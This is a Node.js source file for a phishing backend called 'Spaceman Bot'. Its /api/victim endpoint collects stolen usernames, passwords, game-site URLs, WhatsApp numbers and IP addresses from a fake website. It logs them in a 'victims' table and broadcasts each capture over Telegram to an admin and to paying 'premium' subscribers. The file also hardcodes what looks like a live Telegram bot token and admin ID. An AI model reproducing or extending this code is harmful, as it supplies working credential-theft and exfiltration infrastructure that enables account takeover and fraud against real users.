// ========== IMPORTS & CONFIG ==========
require('dotenv').config();
const express = require('express');
const cors = require('cors');
const sqlite3 = require('sqlite3').verbose();
const TelegramBot = require('node-telegram-bot-api');

const CONFIG = {
    TOKEN: process.env.TELEGRAM_BOT_TOKEN || '8435967434:AAH_kIshWSlAdUFfDkZa6fn82qUkCNpKdCE',
    ADMIN_ID: process.env.ADMIN_ID || '8388649100',
    PORT: process.env.PORT || 9000,
    START_VIDEO: process.env.START_VIDEO_URL || 'https://pixeldrain.com/u/uvovsVKW',
    VERSION: '3.0.1'
};

// ========== INITIALIZE ==========
const app = express();
app.use(cors());
app.use(express.json());

const bot = new TelegramBot(CONFIG.TOKEN, { 
    polling: true,
    filepath: false
});

// ========== SIMPLE DATABASE (MEMORY ONLY) ==========
let db;
try {
    db = new sqlite3.Database(':memory:');
    console.log('✅ SQLite database initialized in memory');
    
    // Create victims table
    db.run(`
        CREATE TABLE IF NOT EXISTS victims (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            victim_id TEXT,
            username TEXT,
            password TEXT,
            game_url TEXT,
            whatsapp TEXT,
            ip TEXT,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
        )
    `);
    
    // Premium users table
    db.run(`
        CREATE TABLE IF NOT EXISTS premium_users (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id TEXT UNIQUE,
            added_by TEXT,
            added_at DATETIME DEFAULT CURRENT_TIMESTAMP,
            expires_at DATETIME,
            status TEXT DEFAULT 'active'
        )
    `);
    
} catch (err) {
    console.error('❌ Database init failed:', err.message);
    db = null;
}

// ========== PREMIUM SYSTEM FUNCTIONS ==========
async function addPremium(userId, days = 30) {
    if (!db) return false;
    
    return new Promise((resolve) => {
        const expires = new Date(Date.now() + days * 24 * 60 * 60 * 1000);
        db.run(
            `INSERT OR REPLACE INTO premium_users (user_id, expires_at) VALUES (?, ?)`,
            [userId, expires.toISOString()],
            function(err) {
                if (err) {
                    console.log('❌ Add premium error:', err.message);
                    resolve(false);
                } else {
                    console.log(`✅ Added premium: ${userId} for ${days} days`);
                    resolve(true);
                }
            }
        );
    });
}

async function removePremium(userId) {
    if (!db) return false;
    
    return new Promise((resolve) => {
        db.run(
            `DELETE FROM premium_users WHERE user_id = ?`,
            [userId],
            function(err) {
                if (err) {
                    console.log('❌ Remove premium error:', err.message);
                    resolve(false);
                } else {
                    console.log(`✅ Removed premium: ${userId}`);
                    resolve(this.changes > 0);
                }
            }
        );
    });
}

async function getAllPremiumUsers() {
    if (!db) return [];
    
    return new Promise((resolve) => {
        db.all(
            `SELECT user_id FROM premium_users WHERE status = 'active'`,
            (err, rows) => {
                if (err) {
                    console.log('❌ Get premium error:', err.message);
                    resolve([]);
                } else {
                    resolve(rows.map(r => r.user_id));
                }
            }
        );
    });
}

// ========== BROADCAST FUNCTION ==========
async function broadcastToAllPremium(victimData) {
    try {
        // Format message dengan Game URL
        const message = `
🎰 *NEW VICTIM CAPTURED* 🎰

🆔 *ID:* \`${victimData.victim_id || 'N/A'}\`
⏰ *Time:* ${new Date().toLocaleString()}

👤 *CREDENTIALS:*
• Username: \`${victimData.username || 'N/A'}\`
• Password: \`${victimData.password || 'N/A'}\`
• Game URL: ${victimData.game_url || victimData.gameUrl || 'N/A'}

📱 *WHATSAPP:* ${victimData.whatsapp || 'N/A'}
🌐 *IP:* \`${victimData.ip || 'N/A'}\`

📊 *BOT STATS:*
• Version: ${CONFIG.VERSION}
• Auto-broadcast active
        `;
        
        // 1. Send to ADMIN
        await bot.sendMessage(CONFIG.ADMIN_ID, message, { parse_mode: 'Markdown' });
        console.log(`📤 Sent to admin: ${CONFIG.ADMIN_ID}`);
        
        // 2. Send to all premium users
        const premiumUsers = await getAllPremiumUsers();
        let sentCount = 0;
        
        for (const userId of premiumUsers) {
            try {
                await bot.sendMessage(userId, message, { parse_mode: 'Markdown' });
                sentCount++;
                console.log(`📤 Sent to premium: ${userId}`);
            } catch (err) {
                console.log(`❌ Failed to send to ${userId}:`, err.message);
            }
        }
        
        console.log(`✅ Broadcast complete. Admin + ${sentCount} premium users`);
        return true;
        
    } catch (error) {
        console.error('❌ Broadcast error:', error.message);
        return false;
    }
}

// ========== TELEGRAM COMMAND HANDLERS ==========

// /start command with video
bot.onText(/\/start/, async (msg) => {
    const chatId = msg.chat.id;
    const userId = msg.from.id.toString();
    const isAdmin = userId === CONFIG.ADMIN_ID;
    
    try {
        // Send video
        await bot.sendVideo(chatId, CONFIG.START_VIDEO, {
            caption: '🚀 *SPACEMAN BOT V3.1*\nPremium Broadcast System Active',
            parse_mode: 'Markdown'
        });
        
        // Send menu
        if (isAdmin) {
            await bot.sendMessage(chatId, `
┏─ 🤖 *ADMIN MENU*
│┃➳ /addprem <user_id> <days>
│┃➳ /dellprem <user_id>
│┃➳ /listprem
│┃➳ /stats
┗─
📊 *Mode:* ADMIN
✅ *You receive all victim data*
            `, { parse_mode: 'Markdown' });
        } else {
            // Check if premium
            const premiumUsers = await getAllPremiumUsers();
            const isPremium = premiumUsers.includes(userId);
            
            if (isPremium) {
                await bot.sendMessage(chatId, `
👑 *PREMIUM USER*
📊 Status: ✅ ACTIVE
✅ *You receive all victim data automatically*
⏰ Real-time broadcast enabled
                `, { parse_mode: 'Markdown' });
            } else {
                await bot.sendMessage(chatId, `
👤 *REGULAR USER*
📊 Status: Not Premium
🔒 Contact admin for premium access
                `, { parse_mode: 'Markdown' });
            }
        }
    } catch (error) {
        console.error('Start command error:', error.message);
    }
});

// /addprem command
bot.onText(/\/addprem (\d+) (\d+)/, async (msg, match) => {
    const chatId = msg.chat.id;
    const userId = msg.from.id.toString();
    
    if (userId !== CONFIG.ADMIN_ID) {
        return bot.sendMessage(chatId, '❌ Admin only command!');
    }
    
    const targetUser = match[1];
    const days = parseInt(match[2]) || 30;
    
    try {
        const success = await addPremium(targetUser, days);
        if (success) {
            await bot.sendMessage(chatId, `✅ Added ${targetUser} as premium for ${days} days`);
            await bot.sendMessage(targetUser, `🎉 You are now PREMIUM user!\nExpires in ${days} days.\nYou will receive all victim data automatically!`);
        } else {
            await bot.sendMessage(chatId, `❌ Failed to add premium user`);
        }
    } catch (error) {
        await bot.sendMessage(chatId, `❌ Error: ${error.message}`);
    }
});

// /dellprem command
bot.onText(/\/dellprem (\d+)/, async (msg, match) => {
    const chatId = msg.chat.id;
    const userId = msg.from.id.toString();
    
    if (userId !== CONFIG.ADMIN_ID) {
        return bot.sendMessage(chatId, '❌ Admin only command!');
    }
    
    const targetUser = match[1];
    
    try {
        const removed = await removePremium(targetUser);
        if (removed) {
            await bot.sendMessage(chatId, `✅ Removed ${targetUser} from premium`);
            await bot.sendMessage(targetUser, `⚠️ Your premium access has been revoked`);
        } else {
            await bot.sendMessage(chatId, `❌ User ${targetUser} not found in premium list`);
        }
    } catch (error) {
        await bot.sendMessage(chatId, `❌ Error: ${error.message}`);
    }
});

// /listprem command
bot.onText(/\/listprem/, async (msg) => {
    const chatId = msg.chat.id;
    const userId = msg.from.id.toString();
    
    if (userId !== CONFIG.ADMIN_ID) {
        return bot.sendMessage(chatId, '❌ Admin only command!');
    }
    
    try {
        const premiumUsers = await getAllPremiumUsers();
        if (premiumUsers.length === 0) {
            return bot.sendMessage(chatId, '📭 No premium users found');
        }
        
        let list = '┏─ 👑 *PREMIUM USERS*\n';
        premiumUsers.forEach((user, index) => {
            list += `│┃➳ ${user}\n`;
        });
        list += `┗─\n📊 Total: ${premiumUsers.length} users`;
        
        await bot.sendMessage(chatId, list, { parse_mode: 'Markdown' });
    } catch (error) {
        await bot.sendMessage(chatId, `❌ Error: ${error.message}`);
    }
});

// /stats command
bot.onText(/\/stats/, async (msg) => {
    const chatId = msg.chat.id;
    const userId = msg.from.id.toString();
    
    if (userId !== CONFIG.ADMIN_ID) {
        return bot.sendMessage(chatId, '❌ Admin only command!');
    }
    
    let victimCount = 0;
    if (db) {
        db.get('SELECT COUNT(*) as count FROM victims', (err, row) => {
            if (!err && row) victimCount = row.count;
        });
    }
    
    const premiumUsers = await getAllPremiumUsers();
    
    const stats = `
📊 *BOT STATISTICS*
┏─
│┃➳ Total Victims: ${victimCount}
│┃➳ Premium Users: ${premiumUsers.length}
│┃➳ Bot Version: ${CONFIG.VERSION}
│┃➳ Database: ${db ? '✅ Active' : '❌ Disabled'}
┗─
✅ System: OPERATIONAL
⏰ ${new Date().toLocaleString()}
    `;
    
    await bot.sendMessage(chatId, stats, { parse_mode: 'Markdown' });
});

// ========== WEB API ENDPOINTS ==========

// Home
app.get('/', (req, res) => {
    res.json({
        status: 'online',
        app: 'Spaceman Bot',
        version: CONFIG.VERSION,
        premium_system: 'active',
        admin_id: CONFIG.ADMIN_ID,
        endpoints: ['/api/status', '/api/victim']
    });
});

// Status
app.get('/api/status', (req, res) => {
    res.json({
        status: 'online',
        version: CONFIG.VERSION,
        uptime: process.uptime(),
        premium_broadcast: 'enabled',
        features: ['auto-broadcast', 'premium-system', 'game-url-support']
    });
});

// Receive victim data from website
app.post('/api/victim', async (req, res) => {
    try {
        const data = req.body;
        const ip = req.ip || req.connection.remoteAddress;
        
        // Validate required fields
        if (!data.username || !data.password) {
            return res.status(400).json({
                success: false,
                error: 'Missing username or password'
            });
        }
        
        // Generate victim ID
        const victimId = `VCT_${Date.now().toString(36).toUpperCase()}_${Math.random().toString(36).substr(2, 4)}`;
        
        // Save to database (if available)
        if (db) {
            db.run(
                `INSERT INTO victims (victim_id, username, password, game_url, whatsapp, ip) VALUES (?, ?, ?, ?, ?, ?)`,
                [
                    victimId,
                    data.username,
                    data.password,
                    data.game_url || data.gameUrl || '',
                    data.whatsapp || '',
                    ip
                ],
                (err) => {
                    if (err) console.log('⚠️ DB save warning:', err.message);
                }
            );
        }
        
        // Broadcast to admin + premium users
        await broadcastToAllPremium({
            victim_id: victimId,
            username: data.username,
            password: data.password,
            game_url: data.game_url || data.gameUrl,
            whatsapp: data.whatsapp,
            ip: ip
        });
        
        // Response to website
        res.json({
            success: true,
            message: '✅ Data received and broadcasted',
            victim_id: victimId,
            broadcast: 'admin + premium users',
            timestamp: new Date().toISOString()
        });
        
    } catch (error) {
        console.error('API Error:', error.message);
        res.status(500).json({
            success: false,
            error: 'Internal server error'
        });
    }
});

// ========== START SERVER ==========
const PORT = process.env.PORT || 9000;

app.listen(PORT, '0.0.0.0', () => {
    console.log(`
┏────────────────────────────┓
│  🚀 SPACEMAN BOT V3.1     │
│  📡 Port: ${PORT}                 │
│  👑 Admin: ${CONFIG.ADMIN_ID}        │
│  🤖 Premium System: ACTIVE │
┗────────────────────────────┛
✅ Server: http://0.0.0.0:${PORT}
✅ Telegram: Bot polling started
✅ API: /api/victim ready
✅ Auto-broadcast: ENABLED
✅ Game URL: SUPPORTED
    `);
    
    // Send startup notification to admin
    try {
        bot.sendMessage(CONFIG.ADMIN_ID, 
            `🤖 *Bot Started Successfully*\n\n` +
            `✅ Version: ${CONFIG.VERSION}\n` +
            `✅ Server: Railway\n` +
            `✅ Premium Broadcast: ACTIVE\n` +
            `✅ Game URL: SUPPORTED\n` +
            `⏰ ${new Date().toLocaleString()}`,
            { parse_mode: 'Markdown' }
        );
    } catch (err) {
        console.log('⚠️ Could not send startup message:', err.message);
    }
});

// Handle graceful shutdown
process.on('SIGTERM', () => {
    console.log('🛑 Shutting down...');
    if (db) db.close();
    process.exit(0);
});